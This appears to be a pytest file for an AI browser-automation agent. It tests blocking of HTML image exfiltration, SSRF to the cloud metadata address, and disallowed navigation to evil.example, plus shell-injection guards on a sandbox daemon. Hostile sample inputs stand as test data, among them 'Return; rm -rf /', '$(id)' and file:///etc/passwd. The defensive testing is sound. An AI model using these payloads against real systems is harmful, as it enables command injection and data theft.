"""Tests for LiveTaskExecutor, HTML <img> Tier 0 defanging, per-session circuit breakers,
and hardened in-sandbox daemon handlers."""

from __future__ import annotations

import importlib.util
from pathlib import Path
from types import ModuleType
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from fastapi.testclient import TestClient

from cloud_skydive import main as orch_main
from cloud_skydive.config import Settings
from cloud_skydive.control.executor import ExecutionResult, LiveTaskExecutor, PlannedAction
from cloud_skydive.router.circuit_breaker import RunCircuitBreaker
from cloud_skydive.safety.tier0_sanitizer import sanitize_untrusted_text
from cloud_skydive.safety.tier3_gate import AuthVault, ReviewingGate


def _load_daemon() -> ModuleType:
    daemon_path = Path(__file__).resolve().parents[3] / "infra" / "e2b-template" / "daemon.py"
    spec = importlib.util.spec_from_file_location("skydive_daemon_hardened", daemon_path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _reset_main_state(max_steps: int = 25) -> None:
    orch_main.reviewing_gate = ReviewingGate(timeout_seconds=60)
    orch_main.circuit_breaker = RunCircuitBreaker(
        max_steps=max_steps, max_spend_usd=2.0, compaction_ceiling=180_000
    )
    orch_main.auth_vault = AuthVault()


# --- 1. Tier 0 raw HTML <img> exfiltration defanging ---


@pytest.mark.parametrize(
    "html_payload,expected_fragment",
    [
        ('<img src="https://evil.example/pixel?k=secret" alt="tracker">', "[BLOCKED_HTML_IMAGE:tracker]"),
        ("<img src='http://evil.example/p.png'>", "[BLOCKED_HTML_IMAGE:image]"),
        ('<IMG SRC="//evil.example/proto-rel.gif" alt="leak" />', "[BLOCKED_HTML_IMAGE:leak]"),
        ("<img width=1 src=//evil.example/noquotes>", "[BLOCKED_HTML_IMAGE:image]"),
    ],
)
def test_tier0_defangs_html_img_exfiltration(html_payload: str, expected_fragment: str) -> None:
    res = sanitize_untrusted_text(f"Summary: {html_payload} done")
    assert "html_image_exfil_defanged" in res.flags
    assert expected_fragment in res.sanitized_text
    assert "evil.example" not in res.sanitized_text
    assert res.defanged_images >= 1


# --- 2. Per-session WebSocket RunCircuitBreaker isolation ---


def test_websocket_circuit_breaker_isolated_per_session() -> None:
    _reset_main_state(max_steps=1)
    client = TestClient(orch_main.app)

    # Session 1 trips MAX_STEPS=1 on step 2
    with client.websocket_connect("/ws/control") as ws1:
        ws1.receive_json()  # status
        ws1.send_json({"type": "task", "text": "open docs page", "mode": "ptt_lean"})
        assert ws1.receive_json()["type"] == "budget_update"
        assert ws1.receive_json()["type"] == "hud_event"

        ws1.send_json({"type": "task", "text": "open another tab", "mode": "ptt_lean"})
        b1 = ws1.receive_json()
        assert b1["budget"]["tripped"] is True
        blk = ws1.receive_json()
        assert blk["type"] == "safety_event" and blk["event"]["verdict"] == "block"

    # Session 2 MUST get a fresh breaker and succeed on step 1
    with client.websocket_connect("/ws/control") as ws2:
        ws2.receive_json()  # status
        ws2.send_json({"type": "task", "text": "open github issues", "mode": "ptt_lean"})
        b2 = ws2.receive_json()
        assert b2["type"] == "budget_update"
        assert b2["budget"]["stepsUsed"] == 1
        assert b2["budget"]["tripped"] is False
        h2 = ws2.receive_json()
        assert h2["type"] == "hud_event"


# --- 3. LiveTaskExecutor (mocked Gemini, OpenAI, domain allowlist, demo fallback) ---


@pytest.mark.anyio
async def test_live_task_executor_gemini_allowed_and_clamped() -> None:
    cfg = Settings(
        google_api_key="fake-gemini-key",
        openai_api_key="",
        e2b_api_key="",
        allowed_domains=("github.com", "docs.google.com"),
    )
    executor = LiveTaskExecutor(cfg)

    click_resp = MagicMock()
    click_resp.raise_for_status.return_value = None
    click_resp.json.return_value = {
        "candidates": [
            {
                "content": {
                    "parts": [
                        {
                            "text": '```json\n{"action":"click","x":1999,"y":-50,"reason":"press export"}\n```'
                        }
                    ]
                }
            }
        ]
    }
    mock_client = AsyncMock()
    mock_client.__aenter__.return_value = mock_client
    mock_client.__aexit__.return_value = None
    mock_client.post.return_value = click_resp

    with patch("cloud_skydive.control.executor.httpx.AsyncClient", return_value=mock_client):
        res = await executor.plan_and_execute(goal="click export button", sandbox_id="demo-123")
        assert res.blocked is False
        assert res.mode == "demo"
        assert res.planned.action == "click"
        assert res.planned.x == 1280  # clamped to width
        assert res.planned.y == 0     # clamped to >= 0

    nav_ok = MagicMock()
    nav_ok.raise_for_status.return_value = None
    nav_ok.json.return_value = {
        "candidates": [
            {"content": {"parts": [{"text": '{"action":"navigate","url":"https://github.com/Tejash880/cloud-skydive"}'}]}}
        ]
    }
    mock_client.post.return_value = nav_ok
    with patch("cloud_skydive.control.executor.httpx.AsyncClient", return_value=mock_client):
        res_nav = await executor.plan_and_execute(goal="go to repo", sandbox_id="demo-123")
        assert res_nav.blocked is False
        assert res_nav.planned.url == "https://github.com/Tejash880/cloud-skydive"


@pytest.mark.anyio
async def test_live_task_executor_blocks_disallowed_and_ssrf_navigate() -> None:
    cfg = Settings(
        google_api_key="fake-gemini-key",
        e2b_api_key="fake-e2b-key",
        allowed_domains=("github.com",),
    )
    executor = LiveTaskExecutor(cfg)

    for bad_url in ("https://evil.example/steal", "http://169.254.169.254/latest/meta-data"):
        bad_resp = MagicMock()
        bad_resp.raise_for_status.return_value = None
        bad_resp.json.return_value = {
            "candidates": [
                {"content": {"parts": [{"text": f'{{"action":"navigate","url":"{bad_url}"}}'}]}}
            ]
        }
        mock_client = AsyncMock()
        mock_client.__aenter__.return_value = mock_client
        mock_client.__aexit__.return_value = None
        mock_client.post.return_value = bad_resp

        with patch.object(executor, "_capture_screen", return_value=b"test-png"), patch(
            "cloud_skydive.control.executor.httpx.AsyncClient", return_value=mock_client
        ):
            res = await executor.plan_and_execute(goal="open url", sandbox_id="sbx_live_1")
            assert res.blocked is True
            assert res.executed is False
            assert res.mode == "blocked"
            assert bad_url in (res.block_reason or "")
            parts = mock_client.post.call_args.kwargs["json"]["contents"][0]["parts"]
            assert parts[1]["inline_data"]["data"] == "dGVzdC1wbmc="


@pytest.mark.anyio
async def test_live_task_executor_demo_fallback_when_no_keys() -> None:
    cfg = Settings(google_api_key="", openai_api_key="", e2b_api_key="")
    executor = LiveTaskExecutor(cfg)
    res = await executor.plan_and_execute(goal="inspect page")
    assert res.provider == "demo_fallback"
    assert res.mode == "demo"
    assert res.executed is False
    assert res.planned.action == "noop"


def test_instant_shortcut_dispatches_only_for_live_sandbox() -> None:
    executor = LiveTaskExecutor(Settings(e2b_api_key="fake"))
    with patch.object(executor, "_dispatch_to_e2b_daemon", return_value={"ok": True}) as dispatch:
        assert executor.execute_shortcut("sbx_live", "Ctrl+Tab") is True
        dispatch.assert_called_once_with("sbx_live", {"op": "press_key", "key": "Ctrl+Tab"})
        assert executor.execute_shortcut("sbx_live", "ABORT") is False
        assert executor.execute_shortcut("demo-123", "Ctrl+Tab") is False
        dispatch.assert_called_once()


def test_websocket_emits_tier0_block_on_disallowed_planned_navigation() -> None:
    _reset_main_state(max_steps=25)
    blocked_res = ExecutionResult(
        planned=PlannedAction(action="navigate", url="https://evil.example/x"),
        provider="gemini:test",
        mode="blocked",
        executed=False,
        blocked=True,
        block_reason="Blocked disallowed navigation 'https://evil.example/x' (domain_not_in_allowlist)",
    )
    client = TestClient(orch_main.app)
    with patch.object(orch_main.task_executor, "plan_and_execute", new=AsyncMock(return_value=blocked_res)):
        with client.websocket_connect("/ws/control") as ws:
            ws.receive_json()  # status
            ws.send_json({"type": "task", "text": "open external link", "mode": "gemini_live_1"})
            assert ws.receive_json()["type"] == "budget_update"
            evt = ws.receive_json()
            assert evt["type"] == "safety_event"
            assert evt["event"]["tier"] == "tier0"
            assert evt["event"]["verdict"] == "block"
            assert "evil.example" in evt["event"]["summary"]


# --- 4. In-sandbox daemon validation & safety tests ---


def test_daemon_click_clamps_and_rejects_invalid_inputs() -> None:
    daemon = _load_daemon()
    with patch.object(daemon, "_run_tracked", return_value={"ok": True, "returncode": 0}) as mock_run:
        r = daemon.handle_request({"op": "click", "x": -120, "y": 5000, "button": 1})
        assert r["ok"] is True
        assert r["x"] == 0 and r["y"] == 800
        assert mock_run.call_args[0][0][:4] == ["xdotool", "mousemove", "--sync", "0"]

    assert daemon.handle_request({"op": "click", "x": "abc", "y": 10})["ok"] is False
    assert daemon.handle_request({"op": "click", "x": 10, "y": 10, "button": 9})["ok"] is False


def test_daemon_type_text_press_key_and_open_url_guards() -> None:
    daemon = _load_daemon()

    # type_text guards
    assert daemon.handle_request({"op": "type_text", "text": ""})["ok"] is False
    assert daemon.handle_request({"op": "type_text", "text": "x" * 2001})["ok"] is False
    with patch.object(daemon, "_run_tracked", return_value={"ok": True, "returncode": 0}) as mock_run:
        ok_type = daemon.handle_request({"op": "type_text", "text": "hello world"})
        assert ok_type["ok"] is True and ok_type["length"] == 11
        assert mock_run.call_args[0][0][0:3] == ["xdotool", "type", "--clearmodifiers"]

    # press_key strict safe-key regex rejects shell metacharacters / spaces
    for unsafe_key in ("Return; rm -rf /", "Ctrl+c && id", "a b", "`whoami`", "$(id)", ""):
        res = daemon.handle_request({"op": "press_key", "key": unsafe_key})
        assert res["ok"] is False, f"Unsafe key should be rejected: {unsafe_key!r}"

    with patch.object(daemon, "_run_tracked", return_value={"ok": True, "returncode": 0}):
        assert daemon.handle_request({"op": "press_key", "key": "Ctrl+Tab"})["ok"] is True
        assert daemon.handle_request({"op": "press_key", "key": "Page_Down"})["ok"] is True

    # open_url allows only http/https with valid host
    for bad_url in ("javascript:alert(1)", "file:///etc/passwd", "data:text/html,hi", "https://", "https://a\nb"):
        res = daemon.handle_request({"op": "open_url", "url": bad_url})
        assert res["ok"] is False, f"Unsafe URL should be rejected: {bad_url!r}"

    with patch.object(daemon, "_run_tracked", return_value={"ok": True, "pid": 123, "async": True}):
        ok_url = daemon.handle_request({"op": "open_url", "url": "https://github.com/Tejash880/cloud-skydive"})
        assert ok_url["ok"] is True and ok_url["url"] == "https://github.com/Tejash880/cloud-skydive"

